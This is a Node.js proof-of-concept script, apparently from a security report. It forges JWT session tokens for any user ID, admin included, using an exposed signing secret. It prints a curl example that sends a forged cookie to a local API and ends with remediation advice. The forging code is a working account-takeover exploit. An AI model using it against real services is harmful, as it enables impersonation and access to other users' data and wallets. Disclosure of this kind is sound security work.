#!/usr/bin/env node
/**
 * JWT Token Forgery PoC
 * 
 * This script demonstrates how the hardcoded JWT secret allows
 * attackers to forge valid session tokens for any user.
 */

const { SignJWT } = require('jose');

// Read the secret from the environment; never hardcode it.
const JWT_SECRET = process.env.JWT_SECRET;
if (!JWT_SECRET) {
  console.error('Set JWT_SECRET in the environment before running this PoC.');
  process.exit(1);
}

const secretKey = new TextEncoder().encode(JWT_SECRET);

/**
 * Forge a session token for any user ID
 */
async function forgeToken(userId) {
  const token = await new SignJWT({})
    .setProtectedHeader({ alg: 'HS256' })
    .setSubject(userId)
    .setIssuedAt()
    .setExpirationTime(new Date(Date.now() + 7 * 24 * 60 * 60 * 1000)) // 7 days
    .sign(secretKey);
  
  return token;
}

/**
 * Display the forging capability
 */
async function main() {
  console.log('='.repeat(60));
  console.log('JWT Token Forgery Proof of Concept');
  console.log('='.repeat(60));
  console.log();
  
  console.log('VULNERABILITY: Hardcoded JWT Secret in .env file');
  console.log('Location: apps/api/.env');
  console.log(`Secret: ${JWT_SECRET}`);
  console.log();
  
  // Demonstrate forging tokens for different users
  const testUserIds = ['1', '12345', 'admin-user', 'target-user'];
  
  console.log('Forging session tokens for test users:');
  console.log('-'.repeat(60));
  
  for (const userId of testUserIds) {
    const token = await forgeToken(userId);
    console.log(`User ID: ${userId}`);
    console.log(`Token: ${token.substring(0, 50)}...`);
    console.log();
  }
  
  console.log('='.repeat(60));
  console.log('EXPLOITATION');
  console.log('='.repeat(60));
  console.log();
  
  console.log('With this forged token, an attacker can:');
  console.log('  1. Access any user\'s profile data');
  console.log('  2. View their projects and contracts');
  console.log('  3. Access wallet information');
  console.log('  4. Perform actions as that user');
  console.log();
  
  console.log('Example curl command:');
  console.log('  curl -H "Cookie: fastwork_session=FORGED_TOKEN" \\');
  console.log('    http://localhost:3333/api/users/me');
  console.log();
  
  console.log('='.repeat(60));
  console.log('REMEDIATION');
  console.log('='.repeat(60));
  console.log();
  
  console.log('1. Rotate the JWT secret immediately');
  console.log('2. Use environment variables from a secrets manager');
  console.log('3. Implement secret rotation policy');
  console.log('4. Invalidate all existing sessions after rotation');
  console.log('5. Implement monitoring for suspicious token patterns');
  console.log();
  
  // Show a secure alternative
  console.log('='.repeat(60));
  console.log('SECURE ALTERNATIVE');
  console.log('='.repeat(60));
  console.log();
  
  const secureSecret = require('crypto').randomBytes(64).toString('hex');
  console.log('Generate secure secret with: node -e "console.log(require(\'crypto\').randomBytes(64).toString(\'hex\'))"');
  console.log();
  console.log('Example secure secret (DO NOT USE THIS ONE):');
  console.log(secureSecret);
}

main().catch(console.error);
